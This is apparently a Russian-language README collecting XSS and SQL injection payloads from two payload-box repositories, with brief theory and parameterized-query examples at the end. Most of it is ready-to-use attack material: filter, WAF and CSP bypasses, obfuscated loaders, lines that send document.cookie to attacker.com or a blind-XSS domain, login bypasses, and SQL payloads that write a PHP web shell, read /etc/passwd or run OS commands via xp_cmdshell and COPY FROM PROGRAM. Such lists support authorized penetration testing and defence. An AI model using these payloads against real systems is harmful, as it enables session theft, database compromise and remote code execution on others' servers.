# 🔐 Payload Collection — XSS & SQL Injection

> Полная коллекция payload'ов для тестирования **XSS** и **SQL Injection** (две из десяти главных уязвимостей **OWASP Top 10**), собранная из репозиториев [payload-box/xss-payload-list](https://github.com/payload-box/xss-payload-list) и [payload-box/sql-injection-payload-list](https://github.com/payload-box/sql-injection-payload-list).

[![Maintenance](https://img.shields.io/maintenance/yes/2026)](https://github.com/payload-box/xss-payload-list)
[![License: MIT](https://img.shields.io/badge/license-MIT-blue.svg)](https://opensource.org/licenses/MIT)
[![OWASP Top 10](https://img.shields.io/badge/OWASP-Top%2010-red.svg)](https://owasp.org/www-project-top-ten/)

---

## 📑 Содержание

- [⚠️ Дисклеймер](#-дисклеймер)
- [🧨 Часть 1. XSS — список payload'ов](#-часть-1-xss--список-payloadов)
  - [Базовые (Basic)](#базовые-basic)
  - [Обход фильтров (Bypass)](#обход-фильтров-bypass)
  - [Полиглоты (Polyglots)](#полиглоты-polyglots)
  - [Blind XSS](#blind-xss)
  - [CSP Bypass](#csp-bypass)
  - [WAF Bypass](#waf-bypass)
  - [Фреймворки (Frameworks)](#фреймворки-frameworks)
  - [Burp Suite Intruder](#burp-suite-intruder)
- [💉 Часть 2. SQL Injection — список payload'ов](#-часть-2-sql-injection--список-payloadов)
  - [Универсальные (Generic)](#универсальные-generic)
  - [Error-based](#error-based)
  - [Time-based (Blind)](#time-based-blind)
  - [Union Select](#union-select)
  - [Auth Bypass](#auth-bypass)
  - [По базам данных (Database-Specific)](#по-базам-данных-database-specific)
  - [WAF Bypass](#waf-bypass-1)
- [📚 Теория](#-теория)
- [🔗 Источники](#-источники)

---

## ⚠️ Дисклеймер

> Данный материал предназначен **исключительно для образовательных целей** и **авторизованного тестирования на проникновение**. Используйте payload'ы только на системах, на которые у вас есть письменное разрешение. Автор и составитель не несут ответственности за любое неправомерное использование приведённой информации.

---

# 🧨 Часть 1. XSS — список payload'ов

## Базовые (Basic)

### `<script>` — теги

```html
<script>alert(1)</script>
<script>alert('XSS')</script>
<script>alert("XSS")</script>
<script>alert(document.cookie)</script>
<script>alert(window.location)</script>
<SCRIPT>alert(1)</SCRIPT>
<ScRiPt>alert(1)</sCrIpT>
<script>confirm(1)</script>
<script>prompt(1)</script>
<script src="http://attacker.com/xss.js"></script>
<script/src="http://attacker.com/xss.js"></script>
<script>eval(atob('YWxlcnQoMSk='))</script>
<script>setTimeout(function(){alert(1)},100)</script>
<script>/* */alert(1)//</script>
<script>
alert(1)
</script>
```

### Обработчики событий (Event Handlers)

```html
<img src=x onerror=alert(1)>
<img src=x onerror=alert('XSS')>
<img src=1 href=1 onerror="javascript:alert(1)">
<svg/onload=alert(1)>
<body onload=alert(1)>
<iframe onload=alert(1)></iframe>
<input type="text" onfocus="alert(1)" autofocus>
<input onblur=alert(1) autofocus><input autofocus>
<select onchange=alert(1)><option>1</option><option>2</option></select>
<textarea oninput=alert(1)></textarea>
<form onsubmit=alert(1)><button>Submit</button></form>
<a href="javascript:alert(1)">Click me</a>
<a onmouseover=alert(1)>Hover me</a>
<button onclick=alert(1)>Click me</button>
<details ontoggle=alert(1)>Toggle me</details>
<video src=x onerror=alert(1)></video>
<audio src=x onerror=alert(1)></audio>
<style>@keyframes x{}</style><xss style="animation-name:x" onanimationend="alert(1)"></xss>
```

## Обход фильтров (Bypass)

### Кодирование (Encoding)

```
%3Cscript%3Ealert(1)%3C%2Fscript%3E
&lt;script&gt;alert(1)&lt;/script&gt;
&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;
%22%3E%3Cscript%3Ealert(1)%3C%2Fscript%3E
\u003cscript\u003ealert(1)\u003c/script\u003e
\x3cscript\x3ealert(1)\x3c/script\x3e
%253Cscript%253Ealert(1)%253C%252Fscript%253E
&lpar;alert&rpar;(1)
<a href="&#106;avascript:alert(1)">Click</a>
<a href="javascript&colon;alert(1)">Click</a>
<img src=x onerror=&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058&#0000097&#0000108&#0000101&#0000114&#0000116&#0000040&#0000049&#0000041>
```

### Обфускация (Obfuscation)

```javascript
<script>eval(String.fromCharCode(97,108,101,114,116,40,49,41))</script>
<img src=x onerror=Function("ale"+"rt(1)")()>
<img src=x onerror=this['al'+'ert'](1)>
<script> (0,eval)('alert(1)') </script>
<input onfocus=location='jav'+'ascript:ale'+'rt(1)' autofocus>
<svg/onload=try{window.x?0:!function(){var x=new XMLHttpRequest;x.open('GET','//attacker.com/?c='+document.cookie),x.send()}()}catch(e){}>
```

#### JSFuck (безалфавитный JavaScript)

```javascript
[][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+!+[]]][([][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+!+[]]]+[])[!+[]+!+[]+!+[]]+(!![]+[][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+!+[]]])[+!+[]+[+[]]]+([][[]]+[])[+!+[]]+(![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[+!+[]]+([][[]]+[])[+[]]+([][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+!+[]]]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(!![]+[])[+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+!+[]]])[+!+[]+[+[]]]+(!![]+[])[+!+[]]]((![]+[])[+!+[]]+(![]+[])[!+[]+!+[]]+(!![]+[])[!+[]+!+[]+!+[]]+(!![]+[])[+!+[]]+(!![]+[])[+[]])()
```

## Полиглоты (Polyglots)

Payload'ы «напиши один раз — работает везде», валидные сразу в нескольких HTML/JS контекстах.

```
javascript://%250Aalert(1)//
" onmouseover=alert(1) //
'>"><script>alert(1)</script>
javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/"/+/onmouseover=1/+/[*/[]/+alert(1)//'>
" ' type=image src=1 onerror=alert(1)
'"><svg/onload=alert(1)>
//"--></script><script>alert(1)</script>
" autofocus onfocus=alert(1) style="
%00"><script>alert(1)</script>
<!--<img src="--><img src=x onerror=alert(1)//">
<script>/*<![CDATA[*/alert(1)/*]]>*/</script>
```

## Blind XSS

Для сценариев Blind XSS (например, через XSS Hunter). Замените `YourXSSHunterDomain` на свой домен.

```html
<script src=//YourXSSHunterDomain></script>
"><script src=//YourXSSHunterDomain></script>
javascript:eval('var a=document.createElement(\'script\');a.src=\'//YourXSSHunterDomain\';document.body.appendChild(a)')
<img src=x id=dmfy onmouseover=alert(1) onerror=eval(atob('dmFyIGE9ZG9jdW1lbnQuY3JlYXRlRWxlbWVudCgnc2NyaXB0Jyk7YS5zcmM9Jy8vWW91clhTU0h1bnRlckRvbWFpbic7ZG9jdW1lbnQuYm9keS5hcHBlbmRDaGlsZChhKQ=='))>
<svg/onload=eval(atob('dmFyIGE9ZG9jdW1lbnQuY3JlYXRlRWxlbWVudCgnc2NyaXB0Jyk7YS5zcmM9Jy8vWW91clhTU0h1bnRlckRvbWFpbic7ZG9jdW1lbnQuYm9keS5hcHBlbmRDaGlsZChhKQ=='))>
<script>
var i=new Image;
i.src="http://YourXSSHunterDomain/?"+document.cookie;
</script>
```

## CSP Bypass

Техники обхода Content Security Policy.

```html
<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.5.8/angular.js"></script><div ng-app><input ng-focus=$event.view.alert(1)></div>
<script src="https://cdnjs.cloudflare.com/ajax/libs/prototype/1.7.2/prototype.js"></script><script>alert(1)</script>
<link rel="prefetch" href="http://attacker.com">
<meta http-equiv="refresh" content="0; url=http://attacker.com">
<script>
    location.href = "http://attacker.com?c=" + document.cookie;
</script>
<!-- Если разрешён 'unsafe-inline' -->
<script>alert(1)</script>
<!-- Если разрешён 'unsafe-eval' -->
<script>eval('alert(1)')</script>
<!-- Обход через JSONP -->
<script src="/api/jsonp?callback=alert(1)"></script>
```

## WAF Bypass

### Cloudflare

```html
<svg/onload=alert(1)>
<a href="javascript:alert(1)">
<img src=x onerror=alert(1)>
<body onload=alert(1)>
<!-- Null-байт -->
<script>%00alert(1)</script>
<!-- Регистр (иногда срабатывает) -->
<ScRiPt>alert(1)</sCrIpT>
<!-- Двойное URL-кодирование -->
%253Cscript%253Ealert(1)%253C%252Fscript%253E
```

### ModSecurity

```html
<img src=x onerror=alert(1)>
<svg/onload=alert(1)>
<!-- Вычисление строки -->
<script>eval('al'+'ert(1)')</script>
<!-- Вложенные теги -->
<scr<script>ipt>alert(1)</script>
<!-- Нестандартные пробелы -->
<img src = x onerror = alert(1)>
```

## Фреймворки (Frameworks)

### AngularJS

```html
{{constructor.constructor('alert(1)')()}}
{{$on.constructor('alert(1)')()}}
<div ng-app ng-csp>{{x=1;x.toString.constructor('alert(1)')()}}</div>
{{'a'.constructor.prototype.charAt=[].join;$eval('x=1} } };alert(1)//');}}
<input ng-focus=$event.view.alert(1)>
<div ng-app>{{'a'.constructor.prototype.charAt=[].join;$eval('x=1} } };alert(1)//');}}</div>
<div ng-app ng-csp><div ng-focus="x=$event;" id=f tabindex=0></div><div ng-repeat="a in [1]" ng-bind="x.view.alert(1)"></div></div>
{{ literal }}
<html ng-app>
{{ 1+1 }}
</html>
```

### Vue.js

```html
{{_openBlock.constructor('alert(1)')()}}
<div v-html="'<img src=x onerror=alert(1)>'"></div>
<div :class="alert(1)"></div>
{{constructor.constructor('alert(1)')()}}
<a :href="'javascript:alert(1)'">Click me</a>
<template v-if="alert(1)"></template>
<div v-bind:id="alert(1)"></div>
<form @submit="alert(1)"></form>
<input @focus="alert(1)" autofocus>
```

### React

```jsx
{/* React экранирует HTML по умолчанию, но опасные паттерны существуют */}
<div dangerouslySetInnerHTML={{__html: '<img src=x onerror=alert(1)>'}} />
<a href="javascript:alert(1)">Click me</a>
{/* если пользователь контролирует href */}
<a href={userInput}>link</a>
{/* если пользователь контролирует spread props */}
<div {...userProps} />
{/* Server Side Rendering (SSR) инъекция */}
<script>window.__PRELOADED_STATE__ = ${JSON.stringify(userObject)}</script>
```

### Svelte

```html
{@html "<img src=x onerror=alert(1)>"}
<a href="javascript:alert(1)">Click me</a>
<!-- SSR Injection -->
<script>window.init = ${JSON.stringify(data)}</script>
```

### jQuery

```javascript
$(function(){
  $('#element').html('<img src=x onerror=alert(1)>');
});
// jQuery < 3.0.0
$('<img src=x onerror=alert(1)>');
// Инъекция через селектор
$(location.hash);
// Инъекция через атрибут
$('div').attr('href', 'javascript:alert(1)');
```

## Burp Suite Intruder

Оптимизированный список для фаззинга в Burp Suite Intruder.

```
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg/onload=alert(1)>
javascript:alert(1)
"><script>alert(1)</script>
</script><script>alert(1)</script>
<body onload=alert(1)>
<iframe onload=alert(1)>
<input onfocus=alert(1) autofocus>
<select onchange=alert(1)>
<textarea oninput=alert(1)>
<form onsubmit=alert(1)>
<details ontoggle=alert(1)>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>
<isindex type=image src=1 onerror=alert(1)>
<marquee onstart=alert(1)>
<object onerror=alert(1)>
<embed src=javascript:alert(1)>
<style>@keyframes x{}</style><xss style="animation-name:x" onanimationend="alert(1)"></xss>
<!--<img src="--><img src=x onerror=alert(1)//">
%3Cscript%3Ealert(1)%3C%2Fscript%3E
&lt;script&gt;alert(1)&lt;/script&gt;
\u003cscript\u003ealert(1)\u003c/script\u003e
'"><svg/onload=alert(1)>
javascript://%250Aalert(1)//
```

---

# 💉 Часть 2. SQL Injection — список payload'ов

## Универсальные (Generic)

```sql
'
''
`
``
,
"
""
/
//
\
\\
;
' or "
-- or # 
' OR '1
' OR 1 -- -
" OR "" = "
" OR 1 = 1 -- -
' OR '' = '
'='
'LIKE'
'=0--+
 OR 1=1
' OR 'x'='x
' AND id IS NULL; --
'''''''''''''UNION SELECT '2
%00
/*…*/ 
+  -- сложение, конкатенация (или пробел в URL)
||  -- (двойной пайп) конкатенация
%  -- индикатор wildcard

@variable  -- локальная переменная
@@variable -- глобальная переменная
```

### Числовые (Numeric)

```sql
AND 1
AND 0
AND true
AND false
1-false
1-true
1*56
-2
```

### Обнаружение таблиц и колонок

```sql
1' ORDER BY 1--+
1' ORDER BY 2--+
1' ORDER BY 3--+

1' ORDER BY 1,2--+
1' ORDER BY 1,2,3--+

1' GROUP BY 1,2,--+
1' GROUP BY 1,2,3--+
' GROUP BY columnnames having 1=1 --

-1' UNION SELECT 1,2,3--+
' UNION SELECT sum(columnname ) from tablename --

-1 UNION SELECT 1 INTO @,@
-1 UNION SELECT 1 INTO @,@,@

1 AND (SELECT * FROM Users) = 1 

' AND MID(VERSION(),1,1) = '5';

' and 1 in (select min(name) from sysobjects where xtype = 'U' and name > '.') --
```

### Time-Based (универсальные)

```sql
,(select * from (select(sleep(10)))a)
%2c(select%20*%20from%20(select(sleep(10)))a)
';WAITFOR DELAY '0:0:30'--
```

### Комментарии

```sql
#     -- комментарий через решётку
/*   -- C-style комментарий
-- - -- SQL комментарий
;%00 -- Nullbyte
`     -- обратная кавычка
```

## Error-based

```sql
 OR 1=1
 OR 1=0
 OR x=x
 OR x=y
 OR 1=1#
 OR 1=0#
 OR x=x#
 OR x=y#
 OR 1=1-- 
 OR 1=0-- 
 OR x=x-- 
 OR x=y-- 
 OR 3409=3409 AND ('pytW' LIKE 'pytW
 OR 3409=3409 AND ('pytW' LIKE 'pytY
 HAVING 1=1
 HAVING 1=0
 HAVING 1=1#
 HAVING 1=0#
 HAVING 1=1-- 
 HAVING 1=0-- 
 AND 1=1
 AND 1=0
 AND 1=1-- 
 AND 1=0-- 
 AND 1=1#
 AND 1=0#
 AND 1=1 AND '%'='
 AND 1=0 AND '%'='
 AND 1083=1083 AND (1427=1427
 AND 7506=9091 AND (5913=5913
 AND 1083=1083 AND ('1427=1427
 AND 7506=9091 AND ('5913=5913
 AND 7300=7300 AND 'pKlZ'='pKlZ
 AND 7300=7300 AND 'pKlZ'='pKlY
 AND 7300=7300 AND ('pKlZ'='pKlZ
 AND 7300=7300 AND ('pKlZ'='pKlY
 AS INJECTX WHERE 1=1 AND 1=1
 AS INJECTX WHERE 1=1 AND 1=0
 AS INJECTX WHERE 1=1 AND 1=1#
 AS INJECTX WHERE 1=1 AND 1=0#
 AS INJECTX WHERE 1=1 AND 1=1--
 AS INJECTX WHERE 1=1 AND 1=0--
 WHERE 1=1 AND 1=1
 WHERE 1=1 AND 1=0
 WHERE 1=1 AND 1=1#
 WHERE 1=1 AND 1=0#
 WHERE 1=1 AND 1=1--
 WHERE 1=1 AND 1=0--
```

### ORDER BY (для определения количества колонок)

```sql
 ORDER BY 1--  ...  ORDER BY 30--
 ORDER BY 31337-- 
 ORDER BY 1#   ...  ORDER BY 30#
 ORDER BY 31337#
 ORDER BY 1    ...  ORDER BY 30
 ORDER BY 31337 
```

### Прочие error-based

```sql
 RLIKE (SELECT (CASE WHEN (4346=4346) THEN 0x61646d696e ELSE 0x28 END)) AND 'Txws'='
 RLIKE (SELECT (CASE WHEN (4346=4347) THEN 0x61646d696e ELSE 0x28 END)) AND 'Txws'='
IF(7423=7424) SELECT 7423 ELSE DROP FUNCTION xcjl--
IF(7423=7423) SELECT 7423 ELSE DROP FUNCTION xcjl--
%' AND 8310=8310 AND '%'='
%' AND 8310=8311 AND '%'='
 and (select substring(@@version,1,1))='X'
 and (select substring(@@version,1,1))='M'
 and (select substring(@@version,2,1))='i'
 and (select substring(@@version,2,1))='y'
 and (select substring(@@version,3,1))='c'
 and (select substring(@@version,3,1))='S'
 and (select substring(@@version,3,1))='X'
```

## Time-based (Blind)

```sql
# от wapiti
sleep(5)#
1 or sleep(5)#
" or sleep(5)#
' or sleep(5)#
" or sleep(5)="
' or sleep(5)='
1) or sleep(5)#
") or sleep(5)="
') or sleep(5)='
1)) or sleep(5)#
")) or sleep(5)="
')) or sleep(5)='
;waitfor delay '0:0:5'--
);waitfor delay '0:0:5'--
';waitfor delay '0:0:5'--
";waitfor delay '0:0:5'--
');waitfor delay '0:0:5'--
");waitfor delay '0:0:5'--
));waitfor delay '0:0:5'--
'));waitfor delay '0:0:5'--
"));waitfor delay '0:0:5'--
benchmark(10000000,MD5(1))#
1 or benchmark(10000000,MD5(1))#
" or benchmark(10000000,MD5(1))#
' or benchmark(10000000,MD5(1))#
1) or benchmark(10000000,MD5(1))#
") or benchmark(10000000,MD5(1))#
') or benchmark(10000000,MD5(1))#
1)) or benchmark(10000000,MD5(1))#
")) or benchmark(10000000,MD5(1))#
')) or benchmark(10000000,MD5(1))#
pg_sleep(5)--
1 or pg_sleep(5)--
" or pg_sleep(5)--
' or pg_sleep(5)--
1) or pg_sleep(5)--
") or pg_sleep(5)--
') or pg_sleep(5)--
1)) or pg_sleep(5)--
")) or pg_sleep(5)--
')) or pg_sleep(5)--
AND (SELECT * FROM (SELECT(SLEEP(5)))bAKL) AND 'vRxe'='vRxe
AND (SELECT * FROM (SELECT(SLEEP(5)))YjoC) AND '%'='
AND (SELECT * FROM (SELECT(SLEEP(5)))nQIP)
AND (SELECT * FROM (SELECT(SLEEP(5)))nQIP)--
AND (SELECT * FROM (SELECT(SLEEP(5)))nQIP)#
SLEEP(5)#
SLEEP(5)--
SLEEP(5)="
SLEEP(5)='
or SLEEP(5)
or SLEEP(5)#
or SLEEP(5)--
or SLEEP(5)="
or SLEEP(5)='
waitfor delay '00:00:05'
waitfor delay '00:00:05'--
waitfor delay '00:00:05'#
benchmark(50000000,MD5(1))
benchmark(50000000,MD5(1))--
benchmark(50000000,MD5(1))#
or benchmark(50000000,MD5(1))
or benchmark(50000000,MD5(1))--
or benchmark(50000000,MD5(1))#
pg_SLEEP(5)
pg_SLEEP(5)--
pg_SLEEP(5)#
or pg_SLEEP(5)
or pg_SLEEP(5)--
or pg_SLEEP(5)#
'\"
AnD SLEEP(5)
AnD SLEEP(5)--
AnD SLEEP(5)#
&&SLEEP(5)
&&SLEEP(5)--
&&SLEEP(5)#
' AnD SLEEP(5) ANd '1
'&&SLEEP(5)&&'1
ORDER BY SLEEP(5)
ORDER BY SLEEP(5)--
ORDER BY SLEEP(5)#
(SELECT * FROM (SELECT(SLEEP(5)))ecMj)
(SELECT * FROM (SELECT(SLEEP(5)))ecMj)#
(SELECT * FROM (SELECT(SLEEP(5)))ecMj)--
+benchmark(3200,SHA1(1))+'
+ SLEEP(10) + '
RANDOMBLOB(500000000/2)
AND 2947=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))
OR 2947=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))
RANDOMBLOB(1000000000/2)
AND 2947=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(1000000000/2))))
OR 2947=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(1000000000/2))))
SLEEP(1)/*' or SLEEP(1) or '" or SLEEP(1) or "*/
```

## Union Select

```sql
 ORDER BY SLEEP(5)
 ORDER BY 1,SLEEP(5)
 ORDER BY 1,SLEEP(5),BENCHMARK(1000000,MD5('A'))
 ORDER BY 1,SLEEP(5),BENCHMARK(1000000,MD5('A')),4
 ORDER BY 1,SLEEP(5),BENCHMARK(1000000,MD5('A')),4,5
 -- ... вплоть до 30 колонок ...
 UNION ALL SELECT 1
 UNION ALL SELECT 1,2
 UNION ALL SELECT 1,2,3
 -- ... вплоть до 30 колонок ...
 UNION ALL SELECT 1#
 UNION ALL SELECT 1,2#
 -- ... вплоть до 30 колонок ...
 UNION ALL SELECT 1-- 
 UNION ALL SELECT 1,2-- 
 -- ... вплоть до 30 колонок ...
 UNION SELECT @@VERSION,SLEEP(5),3
 UNION SELECT @@VERSION,SLEEP(5),USER(),4
 UNION SELECT @@VERSION,SLEEP(5),USER(),BENCHMARK(1000000,MD5('A')),5
 UNION SELECT @@VERSION,SLEEP(5),"'3
 UNION SELECT @@VERSION,SLEEP(5),"'3'"#
 UNION SELECT @@VERSION,SLEEP(5),USER(),4#
 UNION ALL SELECT USER()-- 
 UNION ALL SELECT SLEEP(5)-- 
 UNION ALL SELECT USER(),SLEEP(5)-- 
 UNION ALL SELECT @@VERSION,USER(),SLEEP(5)-- 
```

## Auth Bypass

```sql
'-'
' '
'&'
'^'
'*'
' or ''-'
' or '' '
' or ''&'
' or ''^'
' or ''*'
"-"
" "
"&"
"^"
"*"
" or ""-"
" or "" "
" or ""&"
" or ""^"
" or ""*"
or true--
" or true--
' or true--
") or true--
') or true--
' or 'x'='x
') or ('x')=('x
')) or (('x'))=(('x
" or "x"="x
") or ("x")=("x
")) or (("x"))=(("x
or 1=1
or 1=1--
or 1=1#
or 1=1/*
admin' --
admin' #
admin'/*
admin' or '1'='1
admin' or '1'='1'--
admin' or '1'='1'#
admin' or '1'='1'/*
admin'or 1=1 or ''='
admin' or 1=1
admin' or 1=1--
admin' or 1=1#
admin' or 1=1/*
admin') or ('1'='1
admin') or ('1'='1'--
admin') or ('1'='1'#
admin') or ('1'='1'/*
admin') or '1'='1
admin') or '1'='1'--
admin') or '1'='1'#
admin') or '1'='1'/*
1234 ' AND 1=0 UNION ALL SELECT 'admin', '81dc9bdb52d04dc20036dbd8313ed055
admin" --
admin" #
admin"/*
admin" or "1"="1
admin" or "1"="1"--
admin" or "1"="1"#
admin" or "1"="1"/*
admin"or 1=1 or ""="
admin" or 1=1
admin" or 1=1--
admin" or 1=1#
admin" or 1=1/*
admin") or ("1"="1
admin") or ("1"="1"--
admin") or ("1"="1"#
admin") or ("1"="1"/*
admin") or "1"="1
admin") or "1"="1"--
admin") or "1"="1"#
admin") or "1"="1"/*
1234 " AND 1=0 UNION ALL SELECT "admin", "81dc9bdb52d04dc20036dbd8313ed055
```

## По базам данных (Database-Specific)

### MySQL

```sql
-- Версия и пользователь
SELECT @@VERSION, USER(), DATABASE();

-- Обнаружение таблиц и колонок
SELECT table_name FROM information_schema.tables;
SELECT column_name FROM information_schema.columns WHERE table_name = 'users';

-- Операции с файлами (требуют прав)
SELECT 'malicious code' INTO OUTFILE '/var/www/html/shell.php';
SELECT LOAD_FILE('/etc/passwd');

-- Конкатенация строк
SELECT CONCAT('a', 'b');

-- Дополнительно
' OR 1=1--
' OR 1=1#
" OR 1=1--
" OR 1=1#
admin'--
admin' #
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
SLEEP(5)
' AND (SELECT 1 FROM (SELECT(SLEEP(5)))a)--
' OR (SELECT 1 FROM (SELECT(SLEEP(5)))a)='
```

### PostgreSQL

```sql
-- Версия и пользователь
SELECT version(), current_user, current_database();

-- Обнаружение таблиц и колонок
SELECT tablename FROM pg_catalog.pg_tables WHERE schemaname = 'public';
SELECT column_name FROM information_schema.columns WHERE table_name = 'users';

-- Выполнение и файлы
COPY (SELECT 'malicious') TO '/tmp/test';
CREATE TABLE shell(output text);
COPY shell FROM PROGRAM 'id';
SELECT * FROM shell;

-- Задержка
SELECT pg_sleep(5);

-- Дополнительно
' AND (SELECT 1 FROM (SELECT(pg_sleep(5)))a)--
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' OR 1=1--
```

### Microsoft SQL Server (MSSQL)

```sql
-- Версия и пользователь
SELECT @@VERSION, SUSER_SNAME(), DB_NAME();

-- Обнаружение таблиц и колонок
SELECT name FROM sysobjects WHERE xtype = 'U';
SELECT name FROM syscolumns WHERE id = (SELECT id FROM sysobjects WHERE name = 'users');

-- Выполнение команд (требует включённого xp_cmdshell)
EXEC xp_cmdshell 'whoami';

-- Задержка
WAITFOR DELAY '0:0:5';

-- Дополнительно
' AND 1=1--
' AND 1=2--
' OR 1=1--
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
```

### Oracle

```sql
-- Версия и пользователь
SELECT banner FROM v$version;
SELECT user FROM dual;

-- Обнаружение таблиц и колонок
SELECT table_name FROM all_tables;
SELECT column_name FROM all_tab_columns WHERE table_name = 'USERS';

-- Задержка
BEGIN DBMS_LOCK.SLEEP(5); END;

-- Дополнительно
' OR 1=1--
' UNION SELECT NULL FROM DUAL--
' UNION SELECT NULL,NULL FROM DUAL--
```

### SQLite

```sql
-- Версия
SELECT sqlite_version();

-- Обнаружение таблиц и колонок
SELECT name FROM sqlite_master WHERE type='table';
PRAGMA table_info('users');

-- Операции с файлами (Attach)
ATTACH DATABASE '/var/www/html/shell.php' AS pwn;
CREATE TABLE pwn.shell (code TEXT);
INSERT INTO pwn.shell (code) VALUES ('<?php system($_GET["cmd"]); ?>');

-- Дополнительно
' OR 1=1--
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
```

## WAF Bypass

### Полиглоты

```sql
SLEEP(1) /*' or SLEEP(1) or '" or SLEEP(1) or "*/
' OR 1=1 --
" OR 1=1 --
' OR '1'='1' { % / * / }
```

### Кодирование и обфускация

```
- URL-кодирование:  %27%20OR%201%3D1--
- Hex-кодирование:  0x61646d696e  (MySQL)
- Char-кодирование:  CHAR(39, 79, 82, 39, 49, 39, 61, 39, 49)  (MSSQL)
```

### Альтернативы пробелам

Вместо пробелов попробуйте:

```
/**/          -- комментарии
%09           -- табуляция
%0a           -- перевод строки
%0b           -- вертикальная табуляция
%0c           -- разрыв страницы
%0d           -- возврат каретки
%a0           -- неразрывный пробел
```

### Логические операторы (если `OR`/`AND` заблокированы)

```
||  -- OR
&&  -- AND
^   -- XOR
NOT
```

### JSON-обфускация

Некоторые WAF не парсят SQL внутри JSON-структур:

```json
{"id": "1' OR 1=1--"}
```

### Шпаргалка по обходу WAF

| Техника | Описание | Пример |
| --- | --- | --- |
| **Регистр** | Смешение регистра для обхода простых фильтров. | `uNiOn SeLeCt` |
| **Комментарии** | Встроенные комментарии для разрыва ключевых слов. | `UNI/**/ON SELECT` |
| **URL-кодирование** | Кодирование спецсимволов. | `%27%20OR%201%3D1` |
| **Двойное кодирование** | Двойное кодирование, если WAF декодирует один раз. | `%2527` |
| **Hex-кодирование** | Шестнадцатеричные значения строк. | `0x61646d696e` |
| **Unicode** | Unicode-вариации. | `U+0027` |
| **Пробелы** | Табы, переводы строк как разделители. | `OR%091=1` |
| **HTTP Parameter Pollution** | Разбиение payload'а по параметрам. | `?id=1'/*&id=*/OR 1=1--` |

---

## 📚 Теория

### Что такое XSS?

**Cross-Site Scripting** возникает, когда приложение включает недоверенные данные в новую веб-страницу без должной валидации или экранирования.

| Тип | Описание |
| --- | --- |
| **Reflected XSS** | Вредоносный скрипт приходит из текущего HTTP-запроса. |
| **Stored XSS** | Скрипт хранится в базе данных и отдаётся жертвам позже. |
| **DOM XSS** | Уязвимость находится в клиентском коде, а не серверном. |

### Что такое SQL Injection?

**SQL Injection** — веб-уязвимость, позволяющая атакующему вмешиваться в запросы приложения к базе данных.

| Тип | Описание |
| --- | --- |
| **In-band (Classic)** | Атака и результат идут по одному каналу (Error-based, Union-based). |
| **Error-based** | Использование сообщений об ошибках СУБД для извлечения данных. |
| **Union-based** | Использование оператора `UNION` для комбинирования SELECT. |
| **Inferential (Blind)** | Данные не передаются напрямую — вывод строится по поведению. |
| **Boolean-based** | Ответ зависит от TRUE/FALSE результата запроса. |
| **Time-based** | Ответ зависит от введённой задержки. |
| **Out-of-band** | Использование отдельного канала для сбора результатов. |

### Инструменты для тестирования SQL Injection

- **SQLMap** — автоматический инструмент для SQL-инъекций и захвата БД.
- **jSQL Injection** — Java-инструмент для автоматической инъекции.
- **BBQSQL** — инструмент для Blind SQL-инъекций.
- **NoSQLMap** — автоматизированный NoSQL-сканер.
- **Whitewidow** — сканер SQL-уязвимостей.
- **DSSS** — минималистичный SQLi-сканер.
- **Blind-Sql-Bitshifting** — Blind SQLi через битовый сдвиг.
- **Blisqy** — time-based Blind SQLi в HTTP-заголовках (MySQL/MariaDB).

### Предотвращение SQL Injection

SQL-инъекции можно полностью предотвратить с помощью **параметризованных запросов** (Prepared Statements).

```php
// PHP (PDO)
$stmt = $pdo->prepare('SELECT * FROM users WHERE email = :email');
$stmt->execute(['email' => $email]);
$user = $stmt->fetch();
```

```python
# Python (psycopg2)
cur.execute("SELECT * FROM users WHERE username = %s", (username,))
```

```javascript
// Node.js (mysql2)
connection.execute('SELECT * FROM users WHERE id = ?', [userId]);
```

```go
// Go (database/sql)
db.Query("SELECT name FROM users WHERE id = ?", id)
```

---

## 🔗 Источники

- [payload-box/xss-payload-list](https://github.com/payload-box/xss-payload-list) — XSS payload'ы и документация.
- [payload-box/sql-injection-payload-list](https://github.com/payload-box/sql-injection-payload-list) — SQL Injection payload'ы и документация.
- [OWASP — SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [OWASP — Blind SQL Injection](https://owasp.org/www-community/attacks/Blind_SQL_Injection)
- [OWASP — Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Injection_Prevention_Cheat_Sheet.html)
- [OWASP — Query Parameterization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Query_Parameterization_Cheat_Sheet.html)

---

> **Примечание:** коллекция собрана и структурирована автоматически из двух репозиториев payload-box. Для полного списка (включая отдельные Burp Suite и DB-specific файлы) смотрите исходные репозитории.
